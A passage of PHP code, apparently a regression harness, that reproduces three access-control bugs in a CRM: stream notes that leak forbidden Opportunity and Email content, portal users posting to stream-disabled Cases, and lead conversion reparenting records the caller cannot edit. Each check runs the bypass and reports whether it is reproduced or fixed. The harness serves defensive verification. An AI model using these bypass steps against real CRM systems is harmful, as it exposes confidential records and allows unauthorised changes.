 * and `checkAccess()` checks only `parent` (never `related`), leaking `read=no` related records
 * (`Opportunity`) and `EmailReceived`/`EmailSent` subjects & bodies attached to readable `Account`s.
 *
 * @return array<string, mixed>
 */
function runBug36GlobalStreamLeaksReadNoRelatedAndEmails(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_36_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);

    $viewerName = 'repro_bug36_viewer';
    $viewerPass = 'Bug36Viewer!123';
    reproCreateRegularUserWithRole($setupApp, $viewerName, $viewerPass, [
        'GlobalStream' => true,
        Account::ENTITY_TYPE => ['read' => 'all', 'stream' => 'all'],
        Contact::ENTITY_TYPE => ['read' => 'all', 'stream' => 'all'],
        Opportunity::ENTITY_TYPE => ['read' => 'no', 'stream' => 'no'],
        Email::ENTITY_TYPE => ['read' => 'no', 'stream' => 'no'],
    ]);

    $account = $em->createEntity(Account::ENTITY_TYPE, ['name' => 'BUG36 Visible Account']);
    $visibleContact = $em->createEntity(Contact::ENTITY_TYPE, [
        'firstName' => 'Bug36',
        'lastName' => 'VisibleContact',
        'accountId' => $account->getId(),
    ]);
    $secretOpp = $em->createEntity(Opportunity::ENTITY_TYPE, [
        'name' => 'BUG36_FORBIDDEN_OPP_SECRET',
        'accountId' => $account->getId(),
    ]);
    $secretEmail = $em->createEntity(Email::ENTITY_TYPE, [
        'name' => 'BUG36_CONFIDENTIAL_EMAIL_SUBJECT',
        'status' => Email::STATUS_ARCHIVED,
        'parentType' => Account::ENTITY_TYPE,
        'parentId' => $account->getId(),
    ]);

    // 1. Forbidden related Opportunity note (read=no).
    $secretOppNote = $em->createEntity(Note::ENTITY_TYPE, [
        'type' => Note::TYPE_CREATE_RELATED,
        'parentType' => Account::ENTITY_TYPE,
        'parentId' => $account->getId(),
        'relatedType' => Opportunity::ENTITY_TYPE,
        'relatedId' => $secretOpp->getId(),
    ]);

    // 2. Forbidden EmailReceived note (Email read=no).
    $secretEmailNote = $em->createEntity(Note::ENTITY_TYPE, [
        'type' => Note::TYPE_EMAIL_RECEIVED,
        'parentType' => Account::ENTITY_TYPE,
        'parentId' => $account->getId(),
        'relatedType' => Email::ENTITY_TYPE,
        'relatedId' => $secretEmail->getId(),
        'post' => 'BUG36_CONFIDENTIAL_EMAIL_BODY',
        'data' => (object) [
            'emailId' => $secretEmail->getId(),
            'emailName' => 'BUG36_CONFIDENTIAL_EMAIL_SUBJECT',
        ],
    ]);

    // 3. Positive control note created LAST (highest number, evaluated first in DESC GlobalStream)
    // so a naive checkAccess()-only fix poisoning parent $allowList still reports REPRODUCED instead of ERROR.
    $visibleContactNote = $em->createEntity(Note::ENTITY_TYPE, [
        'type' => Note::TYPE_CREATE_RELATED,
        'parentType' => Account::ENTITY_TYPE,
        'parentId' => $account->getId(),
        'relatedType' => Contact::ENTITY_TYPE,
        'relatedId' => $visibleContact->getId(),
    ]);

    $viewerApp = reproBootAuthenticatedApp($applicationParams, $viewerName, $viewerPass);
    /** @var Acl $viewerAcl */
    $viewerAcl = $viewerApp->getContainer()->getByClass(Acl::class);
    $aclSanityOk = $viewerAcl->checkScope('GlobalStream')
        && $viewerAcl->checkScope(Account::ENTITY_TYPE, Table::ACTION_STREAM)
        && !$viewerAcl->checkScope(Opportunity::ENTITY_TYPE, Table::ACTION_READ)
        && !$viewerAcl->checkScope(Email::ENTITY_TYPE, Table::ACTION_READ);

    $searchParams = SearchParams::create()->withMaxSize(50);

    // Positive control A: Account's own record stream properly hides Opportunity & Email notes.
    /** @var StreamRecordService $recordStreamSvc */
    $recordStreamSvc = $viewerApp->getInjectableFactory()->create(StreamRecordService::class);
    $accStreamIds = [];
    foreach ($recordStreamSvc->find(Account::ENTITY_TYPE, $account->getId(), $searchParams)->getCollection() as $n) {
        $accStreamIds[] = $n->getId();
    }
    $accStreamControlOk = in_array($visibleContactNote->getId(), $accStreamIds, true)
        && !in_array($secretOppNote->getId(), $accStreamIds, true)
        && !in_array($secretEmailNote->getId(), $accStreamIds, true);

    // Exploit: GlobalStream::find().
    /** @var GlobalStreamRecordService $globalStreamSvc */
    $globalStreamSvc = $viewerApp->getInjectableFactory()->create(GlobalStreamRecordService::class);
    $globalCollection = $globalStreamSvc->find($searchParams);
    $globalIds = [];
    $leakedOppName = false;
    $leakedEmailBodyOrSubject = false;
    foreach ($globalCollection->getCollection() as $n) {
        $globalIds[] = $n->getId();
        if ($n->getId() === $secretOppNote->getId()) {
            $leakedOppName = (string) $n->get('relatedName') === 'BUG36_FORBIDDEN_OPP_SECRET';
        }
        if ($n->getId() === $secretEmailNote->getId()) {
            $postStr = (string) $n->get('post');
            $dataJson = json_encode($n->getData(), JSON_THROW_ON_ERROR);
            $leakedEmailBodyOrSubject = str_contains($postStr, 'BUG36_CONFIDENTIAL_EMAIL_BODY')
                || str_contains($dataJson, 'BUG36_CONFIDENTIAL_EMAIL_SUBJECT');
        }
    }

    $globalVisibleContactOk = in_array($visibleContactNote->getId(), $globalIds, true);
    $globalLeakedOpp = in_array($secretOppNote->getId(), $globalIds, true);
    $globalLeakedEmail = in_array($secretEmailNote->getId(), $globalIds, true);

    $controlsOk = $aclSanityOk && $accStreamControlOk && $globalVisibleContactOk;

    if (!$controlsOk) {
        $status = 'ERROR';
    } elseif ($globalLeakedOpp || $globalLeakedEmail) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_36_ID,
        'status' => $status,
        'expected' => 'Account record stream and GlobalStream both return readable Contact related note '
            . '(positive controls), while GlobalStream must NOT return read=no Opportunity or EmailReceived notes.',
        'actual' => sprintf(
            'controls(acl=%s, accStreamOk=%s, globalVisibleContact=%s); '
            . 'globalLeaks[oppNote=%s(name=%s), emailNote=%s(bodyOrSubj=%s)].',
            $aclSanityOk ? 'YES' : 'NO',
            $accStreamControlOk ? 'YES' : 'NO',
            $globalVisibleContactOk ? 'YES' : 'NO',
            $globalLeakedOpp ? 'YES' : 'NO',
            $leakedOppName ? 'YES' : 'NO',
            $globalLeakedEmail ? 'YES' : 'NO',
            $leakedEmailBodyOrSubject ? 'YES' : 'NO',
        ),
        'evidence' => [
            'aclSanityOk' => $aclSanityOk,
            'accStreamControlOk' => $accStreamControlOk,
            'globalVisibleContactOk' => $globalVisibleContactOk,
            'globalLeakedOpp' => $globalLeakedOpp,
            'leakedOppName' => $leakedOppName,
            'globalLeakedEmail' => $globalLeakedEmail,
            'leakedEmailBodyOrSubject' => $leakedEmailBodyOrSubject,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-37: `Classes\AclPortal\Note\AccessChecker::checkEntityCreate()` falls through to
 * `defaultAccessChecker->checkEntityCreate()` when `checkEntityStream($user, $parent)` returns
 * false — and mandatory `Note.create = yes` in `aclPortal.json` unconditionally returns `true`,
 * allowing Portal users to post stream notes onto `stream=no` Cases.
 *
 * @return array<string, mixed>
 */
function runBug37PortalNoteCreateStreamNoBypass(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_37_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    /** @var Config $config */
    $config = $setupApp->getContainer()->getByClass(Config::class);
    $pdo = $em->getPDO();
    $passwordHash = new PasswordHash($config);

    $account = $em->createEntity(Account::ENTITY_TYPE, ['name' => 'BUG37 Portal Account']);
    $contact = $em->createEntity(Contact::ENTITY_TYPE, [
        'firstName' => 'Bug37',
        'lastName' => 'PortalContact',
        'accountId' => $account->getId(),
    ]);
    $case = $em->createEntity(CaseObj::ENTITY_TYPE, [
        'name' => 'BUG37 Stream-Disabled Case',
        'accountId' => $account->getId(),
    ]);

    $portalRole = $em->createEntity(PortalRole::ENTITY_TYPE, [
        'name' => 'repro_bug37_portal_role',
        'data' => (object) [
            Account::ENTITY_TYPE => (object) [
                Table::ACTION_READ => PortalTable::LEVEL_ACCOUNT,
                Table::ACTION_EDIT => Table::LEVEL_NO,
                Table::ACTION_STREAM => PortalTable::LEVEL_ACCOUNT,
            ],
            CaseObj::ENTITY_TYPE => (object) [
                Table::ACTION_READ => PortalTable::LEVEL_ACCOUNT,
                Table::ACTION_EDIT => Table::LEVEL_NO,
                Table::ACTION_STREAM => Table::LEVEL_NO,
            ],
        ],
    ]);

    $portal = $em->createEntity(Portal::ENTITY_TYPE, [
        'name' => 'BUG37 Portal',
        'isActive' => true,
        'customId' => 'bug37portal',
        'portalRolesIds' => [$portalRole->getId()],
    ]);

    $portalUserName = 'repro_bug37_portal_user';
    $portalPass = 'Bug37Portal!123';
    $em->createEntity(User::ENTITY_TYPE, [
        User::FIELD_USER_NAME => $portalUserName,
        'firstName' => 'Bug37',
        'lastName' => 'Customer',
        User::FIELD_PASSWORD => $passwordHash->hash($portalPass),
        User::FIELD_TYPE => User::TYPE_PORTAL,
        User::FIELD_IS_ACTIVE => true,
        'contactId' => $contact->getId(),
        'accountsIds' => [$account->getId()],
        'portalsIds' => [$portal->getId()],
        'portalRolesIds' => [$portalRole->getId()],
    ]);

    // Internal parity sanity check: internal regular user with Case stream=no MUST be blocked.
    $internalUserName = 'repro_bug37_internal';
    $internalPass = 'Bug37Internal!123';
    reproCreateRegularUserWithRole($setupApp, $internalUserName, $internalPass, [
        CaseObj::ENTITY_TYPE => ['read' => 'all', 'edit' => 'no', 'stream' => 'no'],
    ]);
    $internalApp = reproBootAuthenticatedApp($applicationParams, $internalUserName, $internalPass);
    $internalNoteSvc = $internalApp->getContainer()->getByClass(ServiceContainer::class)->get(Note::ENTITY_TYPE);
    $internalBlocked = false;
    try {
        $internalNoteSvc->create((object) [
            'type' => Note::TYPE_POST,
            'parentType' => CaseObj::ENTITY_TYPE,
            'parentId' => $case->getId(),
            'post' => 'BUG37_INTERNAL_SHOULD_FAIL',
        ], CreateParams::create());
    } catch (Forbidden) {
        $internalBlocked = true;
    }

    // Boot genuine PortalApplication as the Portal user.
    $portalApp = reproBootAuthenticatedPortalApp($applicationParams, $portal->getId(), $portalUserName, $portalPass);
    /** @var Acl $portalAcl */
    $portalAcl = $portalApp->getContainer()->getByClass(Acl::class);
    $portalCanStreamAccount = $portalAcl->checkEntityStream($account);
    $portalCanStreamCase = $portalAcl->checkEntityStream($case);
    $portalNoteSvc = $portalApp->getContainer()->getByClass(ServiceContainer::class)->get(Note::ENTITY_TYPE);

    // Positive control: Portal user CAN post Note on Account (stream=account).
    $portalAccountPostOk = false;
    try {
        $posRes = $portalNoteSvc->create((object) [
            'type' => Note::TYPE_POST,
            'parentType' => Account::ENTITY_TYPE,
            'parentId' => $account->getId(),
            'post' => 'BUG37_PORTAL_ALLOWED_ACCOUNT_POST',
        ], CreateParams::create());
        $portalAccountPostOk = $posRes->getEntity()->getId() !== '';
    } catch (Throwable) {
        $portalAccountPostOk = false;
    }

    // Exploit: Portal user posts Note on Case (stream=no).
    $portalCaseBlocked = false;
    $createdCaseNoteId = null;
    try {
        $expRes = $portalNoteSvc->create((object) [
            'type' => Note::TYPE_POST,
            'parentType' => CaseObj::ENTITY_TYPE,
            'parentId' => $case->getId(),
            'post' => 'BUG37_PORTAL_UNAUTHORIZED_CASE_POST',
        ], CreateParams::create());
        $createdCaseNoteId = $expRes->getEntity()->getId();
    } catch (Forbidden) {
        $portalCaseBlocked = true;
    }

    $stmtCount = $pdo->prepare(
        "SELECT COUNT(*) FROM note WHERE parent_type = 'Case' AND parent_id = ? AND post = 'BUG37_PORTAL_UNAUTHORIZED_CASE_POST' AND deleted = 0"
    );
    $stmtCount->execute([$case->getId()]);
    $persistedUnauthorizedCount = (int) $stmtCount->fetchColumn();

    $controlsOk = $internalBlocked
        && $portalCanStreamAccount
        && !$portalCanStreamCase
        && $portalAccountPostOk;

    if (!$controlsOk) {
        $status = 'ERROR';
    } elseif (!$portalCaseBlocked || $persistedUnauthorizedCount > 0) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_37_ID,
        'status' => $status,
        'expected' => 'Internal stream=no user is blocked and Portal user can post on stream=account Account '
            . '(positive controls), while Portal user posting Note on stream=no Case must throw Forbidden '
            . 'with 0 rows persisted.',
        'actual' => sprintf(
            'controls(internalBlocked=%s, portalCanStreamAcc=%s, portalCanStreamCase=%s, portalAccPostOk=%s); '
            . 'portalCasePost(blocked=%s, persistedCount=%d, createdId=%s).',
            $internalBlocked ? 'YES' : 'NO',
            $portalCanStreamAccount ? 'YES' : 'NO',
            $portalCanStreamCase ? 'YES' : 'NO',
            $portalAccountPostOk ? 'YES' : 'NO',
            $portalCaseBlocked ? 'YES' : 'NO',
            $persistedUnauthorizedCount,
            $createdCaseNoteId ?? 'none',
        ),
        'evidence' => [
            'internalBlocked' => $internalBlocked,
            'portalCanStreamAccount' => $portalCanStreamAccount,
            'portalCanStreamCase' => $portalCanStreamCase,
            'portalAccountPostOk' => $portalAccountPostOk,
            'portalCaseBlocked' => $portalCaseBlocked,
            'persistedUnauthorizedCount' => $persistedUnauthorizedCount,
            'createdCaseNoteId' => $createdCaseNoteId,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-38: `Modules\Crm\Tools\Lead\ConvertService::processLinks()` and `getSelectedAccount()`
 * reparent/mutate `read=no`/`edit=no` Meetings, Emails, Documents, and read-only Accounts
 * with zero ACL checks — and silently hijack Meetings whose real parent is an unrelated Case
 * merely because the Lead was listed in `Meeting.leads` attendees.
 *
 * All defect vectors are decoupled into independent assertions so no single partial fix
 * can mask another:
 *   1a/1b. Unrelated-parent hijack on caller-EDITABLE Meeting & Call (`parent = Case`, Lead attendee only).
 *   2a/2b. `edit=no` Meeting & Call reparenting and `contact_meeting`/`call_contact` mutation (`parent = Lead`, owned by other).
 *   3. `read=no`/`edit=no` Email reparenting (`parent = Lead`, owned by other).
 *   4. `read=no`/`edit=no` Document linking (`document_opportunity`, owned by other).
 *   5a/5b. Lead B (`else if ($account)` path, no Opportunity): `account_document` linking a caller-EDITABLE
 *          Document onto an `edit=no` Account, plus reparenting an `edit=no` Meeting onto that Account.
 *
 * @return array<string, mixed>
 */
function runBug38LeadConvertHijacksUnrelatedActivitiesAndEditNoAcl(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_38_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    $pdo = $em->getPDO();

    $otherOwner = reproCreateRegularUserWithRole($setupApp, 'repro_bug38_other', 'Bug38Other!123', [
        Meeting::ENTITY_TYPE => ['read' => 'all', 'edit' => 'all'],
        Call::ENTITY_TYPE => ['read' => 'all', 'edit' => 'all'],
        Email::ENTITY_TYPE => ['read' => 'all', 'edit' => 'all'],
        Document::ENTITY_TYPE => ['read' => 'all', 'edit' => 'all'],
    ]);

    $callerName = 'repro_bug38_caller';
    $callerPass = 'Bug38Caller!123';
    $caller = reproCreateRegularUserWithRole($setupApp, $callerName, $callerPass, [
        Lead::ENTITY_TYPE => ['create' => 'yes', 'read' => 'all', 'edit' => 'all'],
        Contact::ENTITY_TYPE => ['create' => 'yes', 'read' => 'all', 'edit' => 'all'],
        Opportunity::ENTITY_TYPE => ['create' => 'yes', 'read' => 'all', 'edit' => 'all'],
        Account::ENTITY_TYPE => ['create' => 'no', 'read' => 'all', 'edit' => 'own'],
        CaseObj::ENTITY_TYPE => ['read' => 'all', 'edit' => 'all'],
        Meeting::ENTITY_TYPE => ['create' => 'yes', 'read' => 'own', 'edit' => 'own'],
        Call::ENTITY_TYPE => ['create' => 'yes', 'read' => 'own', 'edit' => 'own'],
        Email::ENTITY_TYPE => ['read' => 'no', 'edit' => 'no'],
        Document::ENTITY_TYPE => ['create' => 'yes', 'read' => 'own', 'edit' => 'own'],
    ]);

    $nowTs = time();
    $unrelatedCase = $em->createEntity(CaseObj::ENTITY_TYPE, [
        'name' => 'BUG38 Unrelated Executive Case',
    ]);

    // --- Lead A (converts to NEW editable Opportunity + NEW Contact, no read-only Account): ---
    // Tests positive controls AND decouples Meeting/Call/Email/Document vectors from getSelectedAccount().
    $leadA = $em->createEntity(Lead::ENTITY_TYPE, [
        'firstName' => 'Bug38',
        'lastName' => 'LeadA',
        'assignedUserId' => $caller->getId(),
    ]);

    // Positive controls: caller-editable Meeting & Call whose parent IS $leadA (MUST reparent to new Opportunity).
    $ownLeadMeeting = $em->createEntity(Meeting::ENTITY_TYPE, [
        'name' => 'BUG38 Caller Own Lead Meeting',
        'status' => Meeting::STATUS_PLANNED,
        'dateStart' => gmdate('Y-m-d H:i:s', $nowTs + 3600),
        'dateEnd' => gmdate('Y-m-d H:i:s', $nowTs + 7200),
        'parentType' => Lead::ENTITY_TYPE,
        'parentId' => $leadA->getId(),
        'leadsIds' => [$leadA->getId()],
        'assignedUserId' => $caller->getId(),
    ]);
    $ownLeadCall = $em->createEntity(Call::ENTITY_TYPE, [
        'name' => 'BUG38 Caller Own Lead Call',
        'status' => Call::STATUS_PLANNED,
        'dateStart' => gmdate('Y-m-d H:i:s', $nowTs + 3600),
        'dateEnd' => gmdate('Y-m-d H:i:s', $nowTs + 5400),
        'parentType' => Lead::ENTITY_TYPE,
        'parentId' => $leadA->getId(),
        'leadsIds' => [$leadA->getId()],
        'assignedUserId' => $caller->getId(),
    ]);

    // Vector 1a/1b: Caller-EDITABLE Meeting & Call whose real parent is $unrelatedCase (Lead is attendee only).
    $callerCaseMeeting = $em->createEntity(Meeting::ENTITY_TYPE, [
        'name' => 'BUG38 Caller Own Case Meeting (Lead Attendee Only)',
        'status' => Meeting::STATUS_PLANNED,
        'dateStart' => gmdate('Y-m-d H:i:s', $nowTs + 3600),
        'dateEnd' => gmdate('Y-m-d H:i:s', $nowTs + 7200),
        'parentType' => CaseObj::ENTITY_TYPE,
        'parentId' => $unrelatedCase->getId(),
        'leadsIds' => [$leadA->getId()],
        'assignedUserId' => $caller->getId(),
    ]);
    $callerCaseCall = $em->createEntity(Call::ENTITY_TYPE, [
        'name' => 'BUG38 Caller Own Case Call (Lead Attendee Only)',
        'status' => Call::STATUS_PLANNED,
        'dateStart' => gmdate('Y-m-d H:i:s', $nowTs + 3600),
        'dateEnd' => gmdate('Y-m-d H:i:s', $nowTs + 5400),
        'parentType' => CaseObj::ENTITY_TYPE,
        'parentId' => $unrelatedCase->getId(),
        'leadsIds' => [$leadA->getId()],
        'assignedUserId' => $caller->getId(),
    ]);

    // Vector 2a/2b: edit=no Meeting & Call owned by otherOwner whose parent is $leadA.
    $otherLeadMeeting = $em->createEntity(Meeting::ENTITY_TYPE, [
        'name' => 'BUG38 OtherOwner Lead Meeting',
        'status' => Meeting::STATUS_PLANNED,
        'dateStart' => gmdate('Y-m-d H:i:s', $nowTs + 3600),
        'dateEnd' => gmdate('Y-m-d H:i:s', $nowTs + 7200),
        'parentType' => Lead::ENTITY_TYPE,
        'parentId' => $leadA->getId(),
        'leadsIds' => [$leadA->getId()],
        'assignedUserId' => $otherOwner->getId(),
    ]);
    $otherLeadCall = $em->createEntity(Call::ENTITY_TYPE, [
        'name' => 'BUG38 OtherOwner Lead Call',
        'status' => Call::STATUS_PLANNED,
        'dateStart' => gmdate('Y-m-d H:i:s', $nowTs + 3600),
        'dateEnd' => gmdate('Y-m-d H:i:s', $nowTs + 5400),
        'parentType' => Lead::ENTITY_TYPE,
        'parentId' => $leadA->getId(),
        'leadsIds' => [$leadA->getId()],
        'assignedUserId' => $otherOwner->getId(),
    ]);

    // Vector 3: read=no / edit=no Email owned by otherOwner whose parent is $leadA.
    $adminEmail = $em->createEntity(Email::ENTITY_TYPE, [
        'name' => 'BUG38 Forbidden Admin Email',
        'status' => Email::STATUS_ARCHIVED,
        'parentType' => Lead::ENTITY_TYPE,
        'parentId' => $leadA->getId(),
        'assignedUserId' => $otherOwner->getId(),
    ]);

    // Vector 4: read=no / edit=no Document owned by otherOwner linked to $leadA.
    $adminDoc = $em->createEntity(Document::ENTITY_TYPE, [
        'name' => 'BUG38 Forbidden Admin Document',
        'assignedUserId' => $otherOwner->getId(),
    ]);
    $em->getRDBRepositoryByClass(Lead::class)
        ->getRelation($leadA, 'documents')
        ->relate($adminDoc);

    // --- Lead B (converts to Contact referencing edit=no Account, no Opportunity): ---
    // Vector 5a: Caller-EDITABLE Document linked to $leadB MUST NOT be attached into account_document on edit=no Account.
    // Vector 5b: edit=no Meeting on $leadB MUST NOT be reparented via the `else if ($account)` branch to $readOnlyAccount.
    $readOnlyAccount = $em->createEntity(Account::ENTITY_TYPE, [
        'name' => 'BUG38 ReadOnly Account',
        'assignedUserId' => $otherOwner->getId(),
    ]);
    $leadB = $em->createEntity(Lead::ENTITY_TYPE, [
        'firstName' => 'Bug38',
        'lastName' => 'LeadB',
        'assignedUserId' => $caller->getId(),
    ]);
    $callerDoc = $em->createEntity(Document::ENTITY_TYPE, [
        'name' => 'BUG38 Caller Editable Document',
        'assignedUserId' => $caller->getId(),
    ]);
    $em->getRDBRepositoryByClass(Lead::class)
        ->getRelation($leadB, 'documents')
        ->relate($callerDoc);
    $otherLeadBMeeting = $em->createEntity(Meeting::ENTITY_TYPE, [
        'name' => 'BUG38 OtherOwner LeadB Meeting',
        'status' => Meeting::STATUS_PLANNED,
        'dateStart' => gmdate('Y-m-d H:i:s', $nowTs + 3600),
        'dateEnd' => gmdate('Y-m-d H:i:s', $nowTs + 7200),
        'parentType' => Lead::ENTITY_TYPE,
        'parentId' => $leadB->getId(),
        'leadsIds' => [$leadB->getId()],
        'assignedUserId' => $otherOwner->getId(),
    ]);

    // --- Lead C (converts to Contact referencing EDITABLE Account, NO Opportunity): ---
    // Exercises ALL `else if ($account)` branches independently of `edit=no` Account rejection on Lead B.
    $editableAccount = $em->createEntity(Account::ENTITY_TYPE, [
        'name' => 'BUG38 Editable Account',
        'assignedUserId' => $caller->getId(),
    ]);
    $leadC = $em->createEntity(Lead::ENTITY_TYPE, [
        'firstName' => 'Bug38',
        'lastName' => 'LeadC',
        'assignedUserId' => $caller->getId(),
    ]);
    $leadCOwnMeeting = $em->createEntity(Meeting::ENTITY_TYPE, [
        'name' => 'BUG38 LeadC Caller Own Meeting',
        'status' => Meeting::STATUS_PLANNED,
        'dateStart' => gmdate('Y-m-d H:i:s', $nowTs + 3600),
        'dateEnd' => gmdate('Y-m-d H:i:s', $nowTs + 7200),
        'parentType' => Lead::ENTITY_TYPE,
        'parentId' => $leadC->getId(),
        'leadsIds' => [$leadC->getId()],
        'assignedUserId' => $caller->getId(),
    ]);
    $leadCCaseMeeting = $em->createEntity(Meeting::ENTITY_TYPE, [
        'name' => 'BUG38 LeadC Case Meeting (Attendee Only)',
        'status' => Meeting::STATUS_PLANNED,
        'dateStart' => gmdate('Y-m-d H:i:s', $nowTs + 3600),
        'dateEnd' => gmdate('Y-m-d H:i:s', $nowTs + 7200),
        'parentType' => CaseObj::ENTITY_TYPE,
        'parentId' => $unrelatedCase->getId(),
        'leadsIds' => [$leadC->getId()],
        'assignedUserId' => $caller->getId(),
    ]);
    $leadCCaseCall = $em->createEntity(Call::ENTITY_TYPE, [
        'name' => 'BUG38 LeadC Case Call (Attendee Only)',
        'status' => Call::STATUS_PLANNED,
        'dateStart' => gmdate('Y-m-d H:i:s', $nowTs + 3600),
        'dateEnd' => gmdate('Y-m-d H:i:s', $nowTs + 5400),
        'parentType' => CaseObj::ENTITY_TYPE,
        'parentId' => $unrelatedCase->getId(),
        'leadsIds' => [$leadC->getId()],
        'assignedUserId' => $caller->getId(),
    ]);
    $leadCOtherMeeting = $em->createEntity(Meeting::ENTITY_TYPE, [
        'name' => 'BUG38 LeadC OtherOwner Meeting',
        'status' => Meeting::STATUS_PLANNED,
        'dateStart' => gmdate('Y-m-d H:i:s', $nowTs + 3600),
        'dateEnd' => gmdate('Y-m-d H:i:s', $nowTs + 7200),
        'parentType' => Lead::ENTITY_TYPE,
        'parentId' => $leadC->getId(),
        'leadsIds' => [$leadC->getId()],
        'assignedUserId' => $otherOwner->getId(),
    ]);
    $leadCOtherCall = $em->createEntity(Call::ENTITY_TYPE, [
        'name' => 'BUG38 LeadC OtherOwner Call',
        'status' => Call::STATUS_PLANNED,
        'dateStart' => gmdate('Y-m-d H:i:s', $nowTs + 3600),
        'dateEnd' => gmdate('Y-m-d H:i:s', $nowTs + 5400),
        'parentType' => Lead::ENTITY_TYPE,
        'parentId' => $leadC->getId(),
        'leadsIds' => [$leadC->getId()],
        'assignedUserId' => $otherOwner->getId(),
    ]);
    $leadCAdminEmail = $em->createEntity(Email::ENTITY_TYPE, [
        'name' => 'BUG38 LeadC Forbidden Admin Email',
        'status' => Email::STATUS_ARCHIVED,
        'parentType' => Lead::ENTITY_TYPE,
        'parentId' => $leadC->getId(),
        'assignedUserId' => $otherOwner->getId(),
    ]);
    $leadCAdminDoc = $em->createEntity(Document::ENTITY_TYPE, [
        'name' => 'BUG38 LeadC Forbidden Admin Document',
        'assignedUserId' => $otherOwner->getId(),
    ]);
    $em->getRDBRepositoryByClass(Lead::class)
        ->getRelation($leadC, 'documents')
        ->relate($leadCAdminDoc);

    $callerApp = reproBootAuthenticatedApp($applicationParams, $callerName, $callerPass);
    /** @var Acl $callerAcl */
    $callerAcl = $callerApp->getContainer()->getByClass(Acl::class);
    $aclSanityOk = !$callerAcl->checkEntityEdit($readOnlyAccount)
        && $callerAcl->checkEntityEdit($editableAccount)
        && $callerAcl->checkEntityEdit($ownLeadMeeting)
        && $callerAcl->checkEntityEdit($ownLeadCall)
        && $callerAcl->checkEntityEdit($callerCaseMeeting)
        && $callerAcl->checkEntityEdit($callerCaseCall)
        && !$callerAcl->checkEntityEdit($otherLeadMeeting)
        && !$callerAcl->checkEntityEdit($otherLeadCall)
        && !$callerAcl->checkEntityEdit($otherLeadBMeeting)
        && !$callerAcl->checkEntityRead($adminEmail)
        && !$callerAcl->checkEntityRead($adminDoc)
        && $callerAcl->checkEntityEdit($callerDoc)
        && $callerAcl->checkEntityEdit($leadCOwnMeeting)
        && $callerAcl->checkEntityEdit($leadCCaseMeeting)
        && $callerAcl->checkEntityEdit($leadCCaseCall)
        && !$callerAcl->checkEntityEdit($leadCOtherMeeting)
        && !$callerAcl->checkEntityEdit($leadCOtherCall)
        && !$callerAcl->checkEntityRead($leadCAdminEmail)
        && !$callerAcl->checkEntityRead($leadCAdminDoc);

    /** @var LeadConvertService $convertService */
    $convertService = $callerApp->getInjectableFactory()->create(LeadConvertService::class);

    // Run Lead A conversion (editable Opportunity + Contact).
    $convertedA = $convertService->convert(
        $leadA->getId(),
        LeadConvertValues::create()
            ->with(Contact::ENTITY_TYPE, (object) [
                'firstName' => 'Bug38',
                'lastName' => 'ConvertedContactA',
            ])
            ->with(Opportunity::ENTITY_TYPE, (object) [
                'name' => 'BUG38 Converted Opportunity A',
                'amount' => 1000,
                'amountCurrency' => 'USD',
                'stage' => 'Prospecting',
                'closeDate' => gmdate('Y-m-d', $nowTs + 86400 * 30),
            ]),
        new LeadConvertParams(true),
    );
    $newOppId = (string) ($convertedA->get('createdOpportunityId') ?? '');
    $newContactAId = (string) ($convertedA->get('createdContactId') ?? '');

    // Positive controls: caller's own Lead-parented Meeting & Call MUST reparent to $newOppId.
    $stmtOwnMtg = $pdo->prepare('SELECT parent_type, parent_id FROM meeting WHERE id = ?');
    $stmtOwnMtg->execute([$ownLeadMeeting->getId()]);
    $ownMtgRow = $stmtOwnMtg->fetch(PDO::FETCH_ASSOC);
    $ownMeetingReparentedOk = $newOppId !== ''
        && is_array($ownMtgRow)
        && ($ownMtgRow['parent_type'] ?? '') === Opportunity::ENTITY_TYPE
        && ($ownMtgRow['parent_id'] ?? '') === $newOppId;

    $stmtOwnCall = $pdo->prepare('SELECT parent_type, parent_id FROM `call` WHERE id = ?');
    $stmtOwnCall->execute([$ownLeadCall->getId()]);
    $ownCallRow = $stmtOwnCall->fetch(PDO::FETCH_ASSOC);
    $ownCallReparentedOk = $newOppId !== ''
        && is_array($ownCallRow)
        && ($ownCallRow['parent_type'] ?? '') === Opportunity::ENTITY_TYPE
        && ($ownCallRow['parent_id'] ?? '') === $newOppId;

    // Check Vector 1a/1b: caller's Case-parented Meeting & Call MUST stay on Case:$unrelatedCase.
    $stmtCaseMtg = $pdo->prepare('SELECT parent_type, parent_id FROM meeting WHERE id = ?');
    $stmtCaseMtg->execute([$callerCaseMeeting->getId()]);
    $caseMtgRow = $stmtCaseMtg->fetch(PDO::FETCH_ASSOC);
    $caseMtgTypeAfter = is_array($caseMtgRow) ? (string) ($caseMtgRow['parent_type'] ?? '') : '';
    $caseMtgIdAfter = is_array($caseMtgRow) ? (string) ($caseMtgRow['parent_id'] ?? '') : '';
    $v1CaseMeetingHijacked = $caseMtgTypeAfter !== CaseObj::ENTITY_TYPE
        || $caseMtgIdAfter !== $unrelatedCase->getId();

    $stmtCaseCall = $pdo->prepare('SELECT parent_type, parent_id FROM `call` WHERE id = ?');
    $stmtCaseCall->execute([$callerCaseCall->getId()]);
    $caseCallRow = $stmtCaseCall->fetch(PDO::FETCH_ASSOC);
    $caseCallTypeAfter = is_array($caseCallRow) ? (string) ($caseCallRow['parent_type'] ?? '') : '';
    $caseCallIdAfter = is_array($caseCallRow) ? (string) ($caseCallRow['parent_id'] ?? '') : '';
    $v1bCaseCallHijacked = $caseCallTypeAfter !== CaseObj::ENTITY_TYPE
        || $caseCallIdAfter !== $unrelatedCase->getId();

    // Check Vector 2a/2b: edit=no Meeting & Call MUST stay on Lead:$leadA AND not gain new Contact link.
    $stmtOtherMtg = $pdo->prepare('SELECT parent_type, parent_id FROM meeting WHERE id = ?');
    $stmtOtherMtg->execute([$otherLeadMeeting->getId()]);
